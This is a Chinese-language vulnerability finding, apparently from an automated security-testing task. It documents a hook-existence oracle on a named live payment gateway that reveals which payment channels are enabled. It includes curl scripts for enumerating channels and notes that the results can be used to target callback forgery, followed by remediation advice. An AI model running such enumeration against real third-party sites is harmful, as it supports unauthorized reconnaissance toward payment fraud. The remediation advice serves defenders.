# 支付网关回调钩子存在性 oracle：/merchant-<name>_success.html 的 200/437B vs 501/0B

实例：https://bitkit.money（PremiumBox 支付网关）
来源：task#228 / finding_id=3361（verified / confirmed / low-medium）

## 1. 现象

网关按「钩子名」路由 `/merchant-<hook>_success.html`。**钩子存在与否会给出完全不同的响应**：

| 请求 | 状态码 | 体积 | 正文 |
|---|---|---|---|
| `GET /merchant-advcash_success.html` | **200** | **437B** | `Вы успешно оплатили заявку`（md5 `be518b2c…`） |
| `GET /merchant-perfectmoney_success.html` | **200** | **437B** | 同上（同一 md5） |
| `GET /merchant-<随机不存在>_success.html` | **501** | **0B** | 空体 |
| `GET /merchant-<x>_status.html`（枚举到的钩子） | **501** | 0B | 钩子存在但 status 变体未实现 |

⇒ 200/437B = 该支付渠道的 success 钩子**已启用**；501/0B = 不存在/未实现。
一个零成本、零凭据的**渠道启用状态枚举器**。

## 2. 复现

```bash
H='https://<gateway>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 阴性基线（随机名，必须先做，用于建立 501/0B 语义）
curl -sk --noproxy '*' -A "$UA" "$H/merchant-zzq$(date +%s)_success.html" \
  -D neg.hdr -o neg.bin -w 'NEG %{http_code} %{size_download}\n'
# 期望 501 / 0B

# 已知渠道正面
for m in advcash perfectmoney; do
  printf '%-14s ' "$m"; curl -sk --noproxy '*' -A "$UA" \
    "$H/merchant-${m}_success.html" -o "p_$m.html" -w '%{http_code} %{size_download}\n'
  md5sum "p_$m.html"
done
# 期望 200 / 437B / md5 be518b2c…（两者同体）
head -c 120 p_advcash.html; echo

# 横向枚举（只做点值采样，不做大字典）
for m in payeer webmoney binance coinbase stripe paypal yoomoney qiwi card bank transfer; do
  printf '%-10s ' "$m"; curl -sk --noproxy '*' -A "$UA" "$H/merchant-${m}_success.html" -o /dev/null -w '%{http_code}\n'; sleep 1
done
```

## 3. 判据（必须三态分离）

1. **501 / 0B** = 钩子不存在（不是 404，说明框架对未匹配路由的统一兜底）；
2. **200 / 437B / 固定 md5** = 钩子存在且已启用（同 md5 说明是同一份静态成功页，不因渠道而异）；
3. 换 `<hook>_status.html` / `<hook>_fail.html` 等变体仍 501 ⇒ **只有 success 钩子落地**，
   这是判断「该渠道是否真接进来」的关键（只有 success 页＝配置过回调，但没有状态/失败处理）。

## 4. 关联发现（同目标，注意区分）

- `has_filter` / `status==1` 这类参数落在**另一条**处理链上，与上述静态钩子无关；
  不要因为钩子 200 就宣称「RCE 路径可达」——两者判据不同，需分别验证。
- 同目标其他 `_status` 钩子实测**全 501** ⇒ 不能凭 success 的 200 推断整条支付链路完整。

## 5. 失败/降级原因

| 现象 | 原因 |
|---|---|
| 所有路径都 200 | 打到了 SPA 兜底（看正文是否同一份 index.html） |
| 所有路径都 404 | 路由前缀不同（试 `/payment/merchant-...`、`/api/merchant/...`） |
| 200 但体积不是 437B | 成功页随语言/渠道变化；用 md5 聚类而不是只比体积 |
| 501 带 HTML 正文 | 中间层（CDN/WAF）生成的，不是源站语义 |
| 000 / TLS EOF | 走代理了，加 `--noproxy '*'` |

## 6. 影响与修复

- 零凭据暴露「哪些支付渠道已接入」：可用于定向寻找该渠道的回调伪造/签名缺陷面，
  也能作为业务情报（渠道结构、上线节奏）。
- 仅为状态泄露，无直接资金能力 ⇒ 定 low~medium（依渠道敏感度）。
- 修复：未匹配路由统一返回同一响应（不要用 501 vs 200 区分存在性）；
  回调钩子校验来源与签名，不给匿名 GET 返回业务文案。